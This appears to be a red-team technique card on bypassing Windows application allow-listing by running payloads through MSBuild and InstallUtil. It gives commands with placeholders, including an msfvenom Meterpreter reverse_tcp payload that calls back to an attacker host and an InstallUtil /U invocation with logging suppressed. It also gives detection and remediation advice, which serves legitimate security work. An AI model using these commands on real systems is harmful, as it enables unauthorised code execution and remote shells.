---
id: EXE-DEVUTIL-PROXY
title: "MSBuild & InstallUtil Trusted Developer Utility Execution"
category: execution
attack: ["T1127.001", "T1218.004"]
platforms: ["windows"]
tags: ["awl-bypass", "lolbas", "dotnet", "signed-binary"]
tools: ["MSBuild", "InstallUtil", "csc.exe", "GreatSCT", "msfvenom"]
risk: medium
---
# MSBuild & InstallUtil Trusted Developer Utility Execution

> **ATT&CK:** T1127.001, T1218.004 · **Category:** Execution · **Platforms:** windows · **OPSEC risk:** medium

## Overview

MSBuild and InstallUtil are Microsoft-signed .NET utilities that can compile and execute code supplied in a project file or an installer-class assembly, letting red teams run payloads through trusted developer tooling to bypass naive application allow-listing. MSBuild executes an inline C# task embedded in a .csproj/.xml, while InstallUtil's /U (uninstall) path runs code in an assembly's RunInstaller class. Both are documented LOLBAS and application-whitelisting-bypass execution techniques.

## Commands

```bash
# Compile and run an inline C# task defined in the project XML; no separate compiler and no EXE on disk.
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe <PAYLOAD>.csproj
# Produce shellcode to embed in the MSBuild inline task or the InstallUtil assembly.
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f csharp
# Build the installer-class assembly ([RunInstaller(true)] with an overridden Uninstall method) before transferring it.
csc.exe /target:exe /out:<ASSEMBLY>.exe <SOURCE>.cs
# The /U (uninstall) action invokes the assembly's Uninstall method, executing attacker code via a Microsoft-signed binary.
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U <ASSEMBLY>.exe
# Use the 32-bit framework path (Framework, not Framework64) when a WOW64/x86 context is required.
C:\Windows\Microsoft.NET\Framework\v4.0.30319\MSBuild.exe <PAYLOAD>.xml
```

## Detection & OPSEC

Sysmon Event ID 1 / Security 4688 for msbuild.exe or installutil.exe running outside a developer/build context (spawned by Office, launched from a user-profile or temp path, or under a service account), especially InstallUtil.exe with '/U' or a '/logfile=' that suppresses logging. Sysmon Event ID 7 shows clr.dll/.NET image loads in these processes, and Event ID 3 shows unexpected egress. This is NOISY on genuine build servers where MSBuild is normal, but high-fidelity on workstations and servers that never compile code, where any execution of a project/assembly from a user-writable directory is suspicious.

## Remediation

Deploy WDAC with Microsoft's recommended block rules (MSBuild and InstallUtil are on the application-whitelisting-bypass block list) and/or AppLocker rules that restrict these binaries to developer groups and legitimate build hosts. Remove the .NET Framework/SDK from systems that do not need it, apply least privilege, and alert on MSBuild/InstallUtil executing project or assembly files from user-writable or temp directories or making network connections.

## References

- https://attack.mitre.org/techniques/T1127/001/
- https://attack.mitre.org/techniques/T1218/004/
- https://lolbas-project.github.io/lolbas/Binaries/Msbuild/

